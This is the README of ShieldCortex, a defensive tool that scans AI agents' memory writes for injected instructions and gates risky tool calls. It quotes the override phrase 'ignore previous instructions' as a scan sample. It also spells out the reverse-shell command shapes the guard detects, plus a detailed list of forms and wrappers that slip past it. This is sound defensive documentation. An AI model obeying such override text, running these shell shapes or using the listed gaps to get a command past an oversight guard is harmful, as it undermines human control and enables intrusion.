<p align="center">
  <img src="https://raw.githubusercontent.com/Drakon-Systems-Ltd/ShieldCortex/main/assets/shieldcortex-logo.png" alt="ShieldCortex" width="160" height="160" />
</p>

# ShieldCortex

<p align="center">
  <a href="https://www.npmjs.com/package/shieldcortex"><img src="https://img.shields.io/npm/v/shieldcortex.svg?color=087f8c" alt="npm version"></a>
  <a href="https://opensource.org/licenses/MIT"><img src="https://img.shields.io/badge/License-MIT-blue.svg" alt="License: MIT"></a>
  <a href="https://github.com/Drakon-Systems-Ltd/ShieldCortex"><img src="https://img.shields.io/github/stars/Drakon-Systems-Ltd/ShieldCortex?style=flat&color=087f8c" alt="GitHub stars"></a>
</p>

<p align="center">
  <a href="https://shieldcortex.ai">Website</a> ·
  <a href="https://shieldcortex.ai/docs">Docs</a> ·
  <a href="https://www.npmjs.com/package/shieldcortex">npm</a>
</p>

**Give your AI agent a memory. Keep a say in what it remembers and what it runs.**

An agent reads a project note and finds an instruction you never wrote. Should it remember that instruction for tomorrow? ShieldCortex checks memory writes that pass through it and can quarantine suspicious ones. On supported hosts, its Action Guard can also pause risky tool calls before they run. It does not replace OpenClaw, Hermes, or Claude memory.

[![Output preview: the completed report for the sample scan](assets/demo/first-scan.png)](assets/demo/first-scan.mp4)

**▶ [Watch the output preview](assets/demo/first-scan.mp4)** · A silent clip that opens on the completed report, not a live run. The command and result are also described below.

## Try one scan

Needs Node 22.14+ or 24+ (Node 23 is not supported). Installing globally runs an npm postinstall step that can restart an existing OpenClaw gateway; set `SHIELDCORTEX_SKIP_GATEWAY_RESTART=1` first to prevent that ([restart controls](docs/UPDATING.md)). Then install the CLI and run this harmless example:

```sh
npm install -g shieldcortex
shieldcortex scan "ignore previous instructions"
```

Look for **Result: QUARANTINE**. The scanner flagged the sample; it didn't save it as a memory. The non-zero exit is intentional. This checks one string, not your whole agent. [How scan results work](docs/SCAN.md)

## Connect your agent

```sh
shieldcortex setup
shieldcortex doctor
```

Setup asks which hosts to connect. It can change configuration and restart the OpenClaw gateway. Doctor shows the configured protection for each host. [Install and upgrade details](docs/UPDATING.md)

| Where you work | What you get |
| --- | --- |
| Claude Code or OpenClaw | Screen memory writes. Turn on Action Guard separately to gate tool calls. |
| Hermes | Enable the plugin and local API for tool checks. In enforcing mode, a held call is blocked rather than prompting. |
| Codex, Cursor or another MCP host | A memory scanner the agent can call, not a tool gate. |

**Start with the scan.** Then choose the protection your host supports. [Explore the product](https://shieldcortex.ai) · [What the tests prove](docs/CLAIMS-PROOF.md) · [Release notes](CHANGELOG.md)

If ShieldCortex is useful to you, [star the repository on GitHub](https://github.com/Drakon-Systems-Ltd/ShieldCortex) so other developers can find it.



<details>
<summary>Technical reference: version notes, installation, host behaviour and limits</summary>

5.33.6 is a patch on 5.33.5, for Action Guard, which is off by default. With it
on, some calls may now need approval or be stopped: commands whose name comes
from variables with values written in the same text, and selected recursive
searches of a whole home folder for secret material. This is not full coverage.
No default changes, no configuration change and no database schema change. If you
upgrade by hand, update the OpenClaw plugin with ShieldCortex. See the
[5.33.6 release notes](CHANGELOG.md#5336---2027-01-01).

5.33.5 is a patch on 5.33.4. The default models for automatic notes are now ones
their providers list as active; one of the old defaults ends on 14 January 2027.
A model you set yourself still wins. If you use your own gateway and set no
model, the model it is asked for may have changed. We recommend updating. No
change to the Guard and no database schema change. If you upgrade by hand,
update the OpenClaw plugin with ShieldCortex. The
[5.33.5 release notes](CHANGELOG.md#5335---2027-01-01) say what to set.

5.33.4 is a patch on 5.33.3. For automatic notes, ShieldCortex sends text to a
model provider only when the key, the address and the model clearly belong
together. Some setups will stop getting notes written by a model until you set
an address. If Cloud is on, has a key and your licence includes Cloud sync, the
regular check-in now also sends the ShieldCortex version and whether each
agent's guard is on. We recommend updating. No change to the Guard and no
database schema change. If you upgrade by hand, update the OpenClaw plugin with
ShieldCortex. The [5.33.4 release notes](CHANGELOG.md#5334---2027-01-01) say how
to set the address.

5.33.3 is a patch on 5.33.2. On OpenClaw hosts that report version 2026.9.6 or
later, approval cards can now be laid out for a phone. Some cards there keep
the current layout, and every other host keeps the current card. What is held
and what is blocked does not change. No default changes, no configuration
change and no database schema change. If you upgrade by hand, update the
OpenClaw plugin with ShieldCortex. See the [5.33.3 release
notes](CHANGELOG.md#5333---2026-12-31).

5.33.2 is a patch on 5.33.1. Action Guard reads the options of `git push` in full and a remote's push settings given in the command, so some calls may need approval that went ahead before. The approval prompt and the record say when a held call sends a sensitive file to an outside host named without a URL. We recommend updating. This is not full coverage. No default changes. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.33.2 release notes](CHANGELOG.md#5332---2026-12-31). 5.33.1 is a patch on 5.33.0. An approval counts for the exact call that was approved, and Action Guard reads a command over several lines as the shell joins it. Some calls may need approval or be stopped that went ahead before, and you may need to approve again after the update. The `ws` dependency is updated. We recommend updating. This is not full coverage. No default changes. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.33.1 release notes](CHANGELOG.md#5331---2026-12-31). 5.33.0 is a minor release on 5.32.7. Action Guard also judges the text a shell would run for selected spellings, decoded literals, files a call writes and then runs, and program output routed into a shell. Selected curl and wget calls that may send a credential from the environment need approval. Some commands that went ahead before may now be stopped or need approval. We recommend updating. This is not full coverage. No default changes. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.33.0 release notes](CHANGELOG.md#5330---2026-12-30). 5.32.7 is a patch on 5.32.6. `allowlist add`, `remove` and `scan`, `unfreeze` and the Action Guard question in `setup` use the same operator check as `approve` and `deny`. The check can refuse a person too, for example a command given to `ssh` directly or an editor's remote terminal; the output says what works. Four Action Guard rules are more reliable and match the same commands as before. We recommend updating. This is not full coverage. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.32.7 release notes](CHANGELOG.md#5327---2026-12-29). 5.32.6 is a patch on 5.32.5. Action Guard reads shell text more like the shell does: quoting, redirects, here-documents and the address a command sends data to. Some commands that went ahead before may now be stopped or need approval. This is not full coverage. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.32.6 release notes](CHANGELOG.md#5326---2026-12-29). 5.32.5 is a patch on 5.32.4. Action Guard now treats `#` as a comment only where the shell does, or, in a here-document for another language, where that language does. Some commands that went ahead before may now be stopped or need approval. This is not full coverage. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.32.5 release notes](CHANGELOG.md#5325---2026-12-29). 5.32.4 is a patch on 5.32.3. When ShieldCortex cannot fully summarise a command, the approval card now says which steps it understands and what it can't tell. Which calls raise a card does not change. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.32.4 release notes](CHANGELOG.md#5324---2026-12-28). 5.32.3 is a patch on 5.32.2. The local API now checks tool calls in separate worker threads, with a time limit. While enforcing, when the API reports that a check didn't finish in time, the call needs approval, or is stopped where there is no approval prompt. Some calls are stopped instead, in advisory mode too. Standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change. See the [5.32.3 release notes](CHANGELOG.md#5323---2026-12-28). 5.32.2 is a patch on 5.32.1. The local dashboard now by default only answers under the names localhost, 127.0.0.1 and [::1]. If requests reach it under another name, for example through a proxy that passes on the name you typed, add that name to `SHIELDCORTEX_ALLOWED_HOSTS` and restart the dashboard; see [Dashboard host names](docs/UPDATING.md#dashboard-host-names). Other standard upgrades need no extra steps. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. No database schema change, and Action Guard stays off by default. See the [5.32.2 release notes](CHANGELOG.md#5322---2026-12-27). 5.32.1 is a patch on 5.32.0 and needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. Damaged tags on a stored memory no longer make `recall` fail, and `shieldcortex memories migrate-legacy` leaves damaged tags out. No configuration change, and Action Guard stays off by default. See the [5.32.1 release notes](CHANGELOG.md#5321---2026-12-27). 5.32.0 is a minor release on 5.31.3 and needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. Action Guard stays off by default. When it is on, some calls may be asked about, denied or blocked where they were not before. This is not full coverage. See the [5.32.0 release notes](CHANGELOG.md#5320---2026-12-26). 5.31.3 is a patch on 5.31.2 and needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. `forget` lists and counts only the memories the call can delete. The similarity search of `recall` applies the same filters as its text search, so a recall can return fewer memories than before. No configuration change, and Action Guard stays off by default. See the [5.31.3 release notes](CHANGELOG.md#5313---2026-12-26). 5.31.2 is a patch on 5.31.1 and needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. Searching no longer changes the text of your memories. `forget` with a query and `belowSalience` can delete more memories than before; use `dryRun` to preview the matches. No configuration change, and Action Guard stays off by default. See the [5.31.2 release notes](CHANGELOG.md#5312---2026-12-26). 5.31.1 is a patch on 5.31.0 and needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. With OpenClaw automatic memory on, earlier versions could report a memory as saved when it was not stored. If something was important, save it again. No configuration change, and Action Guard stays off by default. See the [5.31.1 release notes](CHANGELOG.md#5311---2026-12-26). 5.31.0 needs no extra steps for a standard upgrade. If you upgrade by hand, update the OpenClaw plugin with ShieldCortex. If your own code calls the pipeline or `syncQuarantineToCloud` directly and should send quarantined text, see the CHANGELOG. With Cloud sync on, one check decides which quarantine items are prepared for Cloud, and the strictest setting applies. No configuration change, and Action Guard stays off by default. See the [5.31.0 release notes](CHANGELOG.md#5310---2026-12-25). 5.30.1 is a patch on 5.30.0 and needs no extra steps to upgrade. With Cloud memory sync on, a notice about a deleted memory is sent with a fixed title and text, after a check that the memory is not stored locally, and the retry queue gives eligible failed notices another attempt in that form. No configuration change, and Action Guard stays off by default. See the [5.30.1 release notes](CHANGELOG.md#5301---2026-12-24). 5.30.0 is a minor release on 5.29.0. When a memory-file scan queues a file for review, its text is cleaned by the personal-data and credential redactors before it is shortened. The upgrade adds one local database table and two triggers, and changes no stored row. If you send the quarantine list to Cloud in bulk, scan your memory files again first (Memory, Files, **Scan Memory Files** in the dashboard): in full content mode, the default, pending memory-file rows from an earlier version wait for a new scan. If a new scan does not clear a row, review it to close it. No configuration change, and Action Guard stays off by default. See the [5.30.0 release notes](CHANGELOG.md#5300---2026-12-24). 5.29.0 is a minor release on 5.28.0 and needs no extra steps to upgrade. Action Guard stays off by default. When it is on, the Claude Code hook and the OpenClaw plugin read more of the scripts a command runs, so some calls that name many scripts may be asked about or blocked where they were not before. Limits on count, size and time still apply, so this is not full coverage. See the [5.29.0 release notes](CHANGELOG.md#5290---2026-12-23). 5.28.0 is a minor release on 5.27.1 and needs no extra steps to upgrade. It is a minor release because an `xray --ci` run may now report findings or incomplete scans that it did not report before. Action Guard stays off by default. X-Ray scans skill and plugin folders without skipping folders by name and reports what it did not scan, and the skill scan reads the whole file and reports instructions to run a script at setup time, so a skill or plugin can get more findings and a lower score than before. On Linux, eligible Claude CLI runs that OpenClaw starts through its own process relay are recognised (#854). When Action Guard is on, the package check reads `npm`, `npx`, `uv`, `uvx` and `pipx` commands with each tool's own option rules (#1286, #1290). See the [5.28.0 release notes](CHANGELOG.md#5280---2026-12-23). 5.27.1 is a patch on 5.27.0 with two OpenClaw fixes and needs no extra steps to upgrade: an approver error no longer releases a human-only card when the approval broker returned a decision (#1271), and every deny path keeps its denial when its audit write fails (#1273). The first closes the brokered part of the gap the 5.27.0 release notes listed under #1271; without a broker decision the failure policy still applies. See the [5.27.1 release notes](CHANGELOG.md#5271---2026-12-17). 5.27.0 needs no extra steps to upgrade. Action Guard stays off by default. When it is on, it now asks before a read tool opens a recognised credential store (SSH keys, password managers, browser login stores, cloud token caches, env files and similar); when an enforcing approval is asked, only a human answer releases that card on Claude Code and OpenClaw, and an enforcing Hermes plugin, which has no prompt, blocks it. Watch only can still let the call run; the release notes give the other exceptions. Some MCP reads the older rule held, such as public keys and source files, are now allowed; the release notes list every class. It also asks before an OpenClaw `exec` that would keep running after a Gateway restart. `cloud sync --full` reports refused requests by HTTP status. Tag-push lease matching is unchanged; idle lease renewal (#1228) remains unresolved. Since 5.24.0, Doctor's `OpenClaw plugin pins` row and the managed-pin step of `shieldcortex openclaw repair` use OpenClaw's install index on supported default setups, not the newest copy on disk. A pass, or a repair reported clean or healed, requires the selected copy's metadata to match this CLI's bundled plugin metadata; when Doctor cannot verify the pins, it explains why. This fixed the 5.23.0 known issue. 5.24.0 was a minor release because the row can now fail, and the repair exit 1, on some hosts where 5.23.0 exited 0. Before running that repair, upgrade with `shieldcortex update`, which also tries to bring the OpenClaw plugin to the matching version and reports when it could not. 5.23.0 made the Claude Code PreToolUse hook fail closed: setup writes `onFailure: "block"` on new ShieldCortex PreToolUse entries, and setup, `update` and `repair` fill in a missing setting on eligible entries and keep an explicit one (applied by Claude Code 2.1.295 and later, per the Claude Code changelog); with the guard enabled the hook denies a request it cannot parse or read in full. [Release notes](CHANGELOG.md#5270---2026-12-14).

## What it does

- **Tool gate.** Action Guard is off by default on Claude Code and OpenClaw. Whenever it is on, a trusted task runs, a catastrophic command is a hard stop, and a call the guard recognises as changing its own state or config, or switching it off, is held for your approval, or denied when there is no approval prompt. Your chosen posture decides what happens to an ordinary suspicious call. **Watch only** lets it run and logs a warning. **Enforce when ready** starts in shadow, where the call runs and the guard logs what it would have done. It switches to enforcing once its readiness checks pass, and one of those needs reviewed evidence that has not been published yet, so for now it stays in shadow, unless a policy lock is set or readiness cannot be worked out, when it enforces. **Enforcing** holds the call for your approval, or by default denies it when there is no approval prompt. On Claude Code, two kinds of message to your Action Guard webhook carry a plain-English card (5.18+): the denial of a call that needed approval when no prompt was available, and a held approval request. The card gives what, why, who and the exact `shieldcortex approve` command, never the raw command or a credential. Hermes gates tool calls once you enable its plugin and the local API (`shieldcortex api`) is up; the plugin has its own setting, and Hermes has no approval prompt, so a call Action Guard would hold is blocked while enforcing. [Hermes plugin](plugins/hermes/shieldcortex/README.md), [Policy lock](docs/UPDATING.md#policy-lock), [Enforce when ready](docs/UPDATING.md#whats-new-in-54), [What's new in 5.18](docs/UPDATING.md#whats-new-in-518).
- **Memory firewall.** Writes that go through ShieldCortex are scanned before they stick: recognised injection and leaked credentials are quarantined or blocked. [How scan results work](docs/SCAN.md).
- **Memory-directive screen.** A standing order written into agent memory that relaxes a control, claims authority, hides something from you in a direct form, routes secrets, overrides the agent's identity in a direct form, sets a permissive default or sends everything outside is not stored silently. Automatic capture (the Claude Code hooks, the OpenClaw cortex-memory hook and the OpenClaw plugin's assistant-output capture) refuses it. An agent's MCP `remember` or `import_memories` call is held in quarantine, and only you can release that hold, from the dashboard; the MCP `quarantine_review` tool cannot approve it. Your own `shieldcortex remember` is not screened. It is a floor, not an intent detector: deterministic, lexical, English-only, no model call, so a reworded order with no control words gets past it. With Action Guard turned on (it is still off by default), the same screen also runs on an agent's memory-tool write and on its Write or Edit to a memory file, and a hit asks for approval. While the guard enforces in Claude Code or OpenClaw and there is an approver to ask, only a human answer releases it. Hermes has no approval prompt, so an enforcing Hermes install blocks the call; watch-only advisory, the enforce-when-ready shadow and an OpenClaw failure policy of `allow` (only when there is no approval-broker decision) behave as for any other dangerous verdict. The scanner defaults and every other scan label are unchanged. [Details and limits](https://github.com/Drakon-Systems-Ltd/ShieldCortex/blob/main/docs/SCAN.md#memory-directive), [Guard modes](https://github.com/Drakon-Systems-Ltd/ShieldCortex/blob/main/plugins/openclaw/README.md#where-the-action-guard-block-goes), [enforce-when-ready shadow](https://github.com/Drakon-Systems-Ltd/ShieldCortex/blob/main/docs/UPDATING.md#whats-new-in-54), [OpenClaw failure policy](https://github.com/Drakon-Systems-Ltd/ShieldCortex/blob/main/plugins/openclaw/README.md#configuration).
- **Reports changes.** At each fresh Claude Code startup, the agent config watch checks the hooks and MCP servers in Claude Code, OpenClaw, Cursor, Codex and Gemini CLI configs. At each Claude Code session start, the MCP tool-description check compares the tool descriptions of the local MCP servers in your user-level configs with the last check, at most once per 6 hours per server unless its launch config changed. When either finds a change ShieldCortex did not make, it sends one message to your Action Guard webhook, if one is set. They detect and report; they do not block, and the config watch is not live. [Limits](docs/security/agent-config-watch.md), [What's new in 5.17](docs/UPDATING.md#whats-new-in-517), [What's new in 5.14](docs/UPDATING.md#whats-new-in-514).

## What a catch looks like

```bash
shieldcortex scan "ignore previous instructions"
```

```
ShieldCortex Scan Result
──────────────────────────────────────────────────
  Result:      QUARANTINE
  Source:      cli:shieldcortex-scan (attested)
  Provenance:  cli (trusted, L2 not applied)
  Trust:       0.90
  Sensitivity: PUBLIC
  Anomaly:     0.00
  Reason:      Quarantined: Instruction injection detected (confidence: 0.8)
  Threats:     instruction_injection
  Patterns:    hidden_instruction
```

That string was caught and quarantined. Nothing was stored as a memory, and the exit code is non-zero so a script or CI job can act on it. [How scan results work](docs/SCAN.md).

<!-- TODO: demo recording. Uncomment when assets/demo.gif exists.
![ShieldCortex catching an injection scan](assets/demo.gif)
-->

## Install

Requires Node 22.14+ or 24+. Upgrading from 4.x? Read [Upgrading to 5](docs/UPGRADING-5.md) first. [Node 20, Node 23, and what npm does](docs/UPDATING.md#node-requirement).

```bash
npm install -g shieldcortex
shieldcortex setup
shieldcortex doctor
```

Bare `setup` asks before wiring each host (`setup <host>` wires that host without asking). Setup can change Claude Code and OpenClaw config files, and may restart the OpenClaw gateway: [what setup writes](#setup-details). Details: [Updating](docs/UPDATING.md#updating), [Storage maintenance](docs/UPDATING.md#storage-maintenance), [What postinstall does](docs/openclaw-integration.md#install-time-refresh-postinstall), [Offline embedding cache](docs/offline-embeddings.md).

<a id="setup-details"></a>
<details><summary>What setup writes, and installs without lifecycle scripts</summary>

`setup` is the onboarding command: it prints one host table and asks before wiring each host. `shieldcortex setup claude` skips the table and runs the Claude Code install without asking. That install can write `~/.claude/CLAUDE.md`, `~/.claude.json` and `~/.claude.json.bak-shieldcortex` if it replaces the file, `~/.claude/settings.json` and `~/.claude/settings.json.bak-shieldcortex` if it replaces the file, and `~/.claude/hooks/cortex-memory/` unless any detected hook root already has a cortex-memory directory. If that hook installer runs against a writable OpenClaw root, it can also copy the OpenClaw hook, install or register the realtime plugin, snapshot and rewrite `openclaw.json`, and may restart the gateway. Two older names still work. `quickstart` takes the same targets as `setup`'s guided path, without hook flags or `uninstall`. `install` is not the wizard: it runs that same Claude Code install as `setup claude`, and is kept for existing scripts and the `--without-*` hook opt-outs. Within 5.x, update with [`shieldcortex update`](docs/UPDATING.md#updating).

If npm skipped the package's lifecycle scripts (for example `--ignore-scripts`, or `ignore-scripts=true` in an npm config), ShieldCortex's postinstall did not run. On a global install that step wires no host. It prints the next step, checks that the database engine loads, writes a default `~/.shieldcortex/config.json` when none exists, refreshes an OpenClaw integration that is already present, and on macOS restarts a dashboard service still running an older build. Skipping it does not skip onboarding: run `shieldcortex setup`, then `shieldcortex doctor`. Without that config file, prompt-time recall stays off until you turn it on. [What postinstall does](docs/openclaw-integration.md#install-time-refresh-postinstall).

</details>

## Where it can block

Action Guard stays off until you turn it on. That shared setting is the tool gate for Claude Code and OpenClaw. A bare `sudo shieldcortex protect` turns it on and pins that posture. [Policy lock](docs/UPDATING.md#policy-lock). The Hermes plugin does not read the shared setting; it has its own (below).

When an agent installs a package by name (`npm`, `pnpm`, `yarn`, `bun`, `npx`, `pip`, `uv`, `uvx`, `pipx`), Action Guard first looks the exact version up in OSV and the package registry. A package OSV lists as known malicious is blocked on every posture, watch-only included; when OSV lists a malicious release under a package name and the version you would install cannot be confirmed, the install stays blocked until you pin a version. A published advisory, a version younger than `actionGuard.packageVetting.minAgeDays` days (default 7) or install scripts only add reasons to the approval card and the audit row; they never block on their own. An OSV answer that is not in the documented shape counts as a lookup that could not finish. The agent-config watch runs the same lookup, report-only, for an MCP server entry it reports as added or changed. A lookup that cannot finish is reported as unchecked, never read as clean, and the install goes ahead as the guard would otherwise decide, except that a recently cached known-malicious hit still blocks. Malformed cache rows are discarded individually, so they cannot cancel another package's online or valid cached malicious hit. `actionGuard.packageVetting.enabled: false` turns the check off, but not under a policy lock or the strict fail-closed posture, which drop that opt-out. [Package vetting](docs/security/package-vetting.md).

Reverse shells (since 5.20.4, #1005). Action Guard is off by default, and nothing here turns it on. With it on, a command that wires a shell to a network socket, so another machine can run commands here, is held for approval with the `reverse-shell` signal. That is the dangerous approval tier, never a block, never the catastrophic tier, and it does not feed the secret-egress check. The signal covers common shapes in four families: netcat (`nc`, `ncat`, `netcat`) with an exec flag (`-e`, `-c`, `--exec`, `--sh-exec`) or with its output piped into a shell; socat with an `EXEC:`, `SYSTEM:` or `SHELL:` address next to a network address, in either order; a shell whose stdin is a `/dev/tcp` or `/dev/udp` socket, redirected or duplicated from a descriptor opened with `exec`; and an interactive shell (`sh -i`, `bash -i`) piped into netcat. It reads through the wrapper commands `sudo`, `doas`, `env`, `nohup`, `timeout`, `time`, `stdbuf`, `nice`, `ionice`, `setsid`, `command`, `builtin` and `exec` (only these, at any path, with their own options and option arguments) and BusyBox applet dispatch (`busybox nc`); the first word a wrapper does not take is the command, so `env echo nc -e` only prints. It also reads shell keywords such as `if`, `while` and `{` at the start of a command, and a command or flag quoted as a whole word. While the guard enforces in Claude Code or OpenClaw and there is an approver to ask, only a human answer releases it: the approval prompt (in OpenClaw, its own allow-once/deny approval request), or `shieldcortex approve` typed in your own terminal. An `actionGuard.autoApprove` entry never releases it, not even one naming `network_egress` (the action it shares with ordinary uploads), `exec`, `egress` or the signal itself, and neither does an approval-broker pre-clear; in OpenClaw the broker never approves it on an unanswered timeout either. The exceptions, where it can run with no human answer, are the ones every dangerous-tier call has: watch-only advisory mode (`enforce: false`), which runs it with a warning; the enforce-when-ready shadow, which runs it with a would-hold record; and an OpenClaw session whose failure policy for high severity is `allow` (the default is `deny`), when the session is unattended with no approver and no approval-broker decision, when the approver fails with an error and there is no approval-broker decision, or when the guard cannot be reached. It is not eligible for ShieldCortex's one-tap phone approve (#815), because the commands would come from the other machine at run time and no card can show them; OpenClaw still raises its own approval request for it, and answering that is a human answer. Hermes reads its own setting (below) and has no approval prompt, so an enabled Hermes plugin blocks the call while enforcing (its default) and lets it run in advisory mode. When the guard cannot be reached (for Claude Code and OpenClaw with Action Guard on, for Hermes with its plugin enabled), the Claude Code hook, the OpenClaw plugin and the Hermes plugin fall back to a copy of the same pattern: the Claude Code hook still asks, the OpenClaw plugin denies unless its failure policy for high severity is `allow`, and Hermes blocks while enforcing; in advisory mode (`enforce: false`, or Hermes' `SHIELDCORTEX_ENFORCE=0`) the fallback lets it run. In the fallback too, a quoted mention under a data command such as `echo`, `grep` or `gh --body` stays allowed, Markdown backticks inside single quotes included, and a shell comment (`# docs: 'nc -e'`) runs nothing, as with the guard up. The fallback skips only a comment it is sure of, and only in comment lines before the first command and on that command's line (an alias defined on one line can change how bash reads the next). From the first `$(…)`, `${…}`, backtick, heredoc, `((`, `[[`, line continuation or `#` inside an unclosed `[` (an array subscript such as `a[ #]=v` keeps the `#` as data) onward, it reads every `#` as text. So a mention in a later comment can still ask or be denied while the guard is down. Port checks (`nc -z`), local listeners, port forwards, `ssh`, a script piped into `tee`, a socket read or written by a program that is not a shell (such as the bash `/dev/tcp` HTTP idiom), and quoted mentions in `echo`, `grep`, a commit message or `gh --body` stay allowed. This asks before common reverse-shell shapes run; it does not catch every one, and it is not a complete defence against reverse shells. Not covered: interpreter one-liners (Python, Perl, PHP, Ruby), `openssl s_client`, awk's `/inet/tcp`, telnet, network data piped into a non-interactive shell other than straight from netcat, a command name built at run time (values written in the same command are put in where the guard can tell them), a name with a quote inside it, a function body (`f(){ nc … -e /bin/sh; }; f`, `function f { …; }`), a `case` arm, `coproc`, a socket opened by a leading redirection (`3<>/dev/tcp/h/4444 bash <&3 >&3`), a wrapper not in the list above (such as `chroot`, `unshare`, `strace`, `watch`, `flock`, `xargs`, `runuser` or `toybox`), a shell other than `sh`, `bash`, `zsh`, `dash`, `ksh` and `ash` (such as `rbash`, `mksh`, `fish`, or `busybox sh` as the pipe target), a pipe chain with another stage between netcat and the shell (`nc h 4444 | tee x | sh`, `nc h 4444 | env sh`) or between the shell and netcat (`sh -i | busybox nc …`, `sh -i | socat - tcp:…`), and, with the guard up, a quoted command that `xargs … sh -c` hands to a shell (`echo '…' | xargs -I{} sh -c '{}'`, a gap every signal shares; the fallback asks). Known false positive: `nc -c` always asks, though `-c` does not run a command everywhere: on OpenBSD it turns on TLS, and on macOS and FreeBSD it sends CRLF line endings, so `nc -c h 25` asks too.

| Host | Memory scan | Tool gate |
|---|---|---|
| Claude Code | yes | bound (PreToolUse) |
| OpenClaw | yes | bound (`before_tool_call`) |
| Hermes | via the local API | bound (`pre_tool_call`) |
| Codex, Cursor, Copilot, MCP | if the agent calls the tools | not a gate |
| LangChain, Python SDK | if you call `scan` or `save` | not a gate |
| Claude SDK browser / computer toolsets (TypeScript) | no | observe by default; `mode: 'enforce'` refuses or holds for approval (`shieldcortex/toolsets`, 5.8+) |

`shieldcortex doctor` prints the same split: `memory + tool gate` for a host that can deny, and memory only, not a gate, for one that cannot. Its `Action guard posture` row shows the configured posture of each gate plane: the Claude Code hook, the OpenClaw plugin (its `openclaw.json` entry merged over the shared setting, then the policy lock) and Hermes (from the Hermes process's own self-report only, since Hermes does not read the shared setting).

<details><summary>Host details and limits</summary>

It fails when the hook and the plugin disagree, or when Hermes reports a looser posture than they hold; Hermes reporting a tighter one is shown, not failed. `shieldcortex guard posture` prints the same reading and changes nothing. These are configured postures, not a check of running processes. It will not print "protected" for a host that cannot deny.

Hermes gates tool calls once you run `hermes plugins enable shieldcortex` and the local API (`shieldcortex api`) is up. The enabled plugin enforces by default, whatever the shared Action Guard setting says: it blocks unless `SHIELDCORTEX_ENFORCE` opts it out (`0`, `false`, `no`, `off` or `advisory`). Hermes has no approval prompt, so a call Action Guard would hold for approval is blocked while enforcing. Advisory mode still blocks Action Guard's hard-block verdicts and recognised calls that would change the guard's own state or config (a plain read of its config with `ls`, `cat`, `head`, `tail`, `wc`, `stat`, `du`, `grep` or `jq` and plain arguments is not one of them; a read with an environment prefix, an option the guard cannot prove harmless, a redirection, nested execution or an interpreter still is). While the API is unreachable, its bounded fallback scan blocks the self-protection and catastrophic shapes it recognises in every mode, and recognised dangerous shapes while enforcing (the default). In advisory mode, the fallback blocks only the recognised self-protection and catastrophic shapes, and a fallback surface too large for it to read in full. [Hermes plugin](plugins/hermes/shieldcortex/README.md). Codex, Cursor, VS Code, and other MCP hosts get a memory server the model may call. That server is a scanner, not a deny.

If the Claude Code hook script, or a helper it imports, fails to load or the hook exits with an error, recognised catastrophic commands still get a specific denial, even with the guard off (every Claude Code build); those patterns are blunt, so while the hook is broken they also stop routine recursive force-deletes. Any other failure of the effective synchronous hook is down to Claude Code: on 2.1.295 and later (per the Claude Code changelog), the entry's `onFailure: "block"` makes Claude Code block the call, even with the guard off. That includes every call while the hook cannot start or answer at all, which gets no specific denial. Fail-closed is not supported on older builds; upgrade Claude Code. To recover, fix the install (`shieldcortex doctor` shows the repair). To opt down for good, set that entry's `onFailure` to `"continue"` (setup, `update` and `repair` keep it), or turn the guard off with `actionGuard.enabled:false`, which applies while the hook can still start. Do not delete the entry: while another ShieldCortex hook remains in the file, `update` and `repair` add it back. [Full note](docs/UPDATING.md#claude-code-hook-fallback).

The optional enforce-when-ready posture runs the dangerous tier in shadow until this install's own audit shows the guard is operable and reviewed evidence for the running version exists. No such evidence ships yet, so today it stays in shadow and says so. [What's new in 5.4](docs/UPDATING.md#whats-new-in-54).

Native-exec audit signal (5.19+). With Action Guard on, the Claude Code hook and the OpenClaw plugin record, per session, the paths the agent wrote (write tools, shell redirections, `tee`, `dd of=`, `curl -o`, `wget -O`) or compiled (`cc`, `gcc`, `clang`, `rustc` and other compilers with `-o`, `go build -o`; a default `a.out` except for `rustc`/`ghc`). When a later call runs, preloads (`LD_PRELOAD`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`) or names one of those files, and it is now an ELF, Mach-O or PE image that the recorded call changed, the audit row gets a `nativeExec` field: `exec`, `load` or `reference`, plus `agent-written`, `compiled-output` or `ambiguous`. A compile and run in the same call is logged with `sameCall`: that is prospective, named from the compile command without reading the output's header, so it does not prove the compile or the run happened, and statement order is not modelled. It is a log entry only. It never denies, holds, escalates or changes severity, including in a tainted OpenClaw session. It is best effort: a path built at runtime, a bare command name found on PATH, a computed `cd`, a write it does not recognise (`cp`, archive extraction) or a call with no session id is not logged, and executable-memory mapping is not covered. The `nativeExec` field holds no path text (other row fields, such as the redacted args, may). Each record under `~/.shieldcortex/native-provenance/` is named by a keyed hash of the path and holds only a kind, a stat of the file before the call and a timestamp. A session's records are swept once its store directory has gone over 24 hours without changing, checked when another session records for the first time, not on a timer. The directory changes only when the session records something, so running or probing recorded files does not keep it alive. The sweep removes only expired session directories, and the store refuses to write, read or sweep through a symlink or special file already in place when it checks (a concurrent swap is not closed). A file starting `MZ`, or a Java class file, can be labelled as native. `auditAllows: false` turns these rows off with the other allow rows. [What's new in 5.19](docs/UPDATING.md#whats-new-in-519).

`shieldcortex policy-evidence` (5.5+) reports what each runtime's own self-report says it is enforcing, as local self-reports rather than attestation. [What's new in 5.5](docs/UPDATING.md#whats-new-in-55).

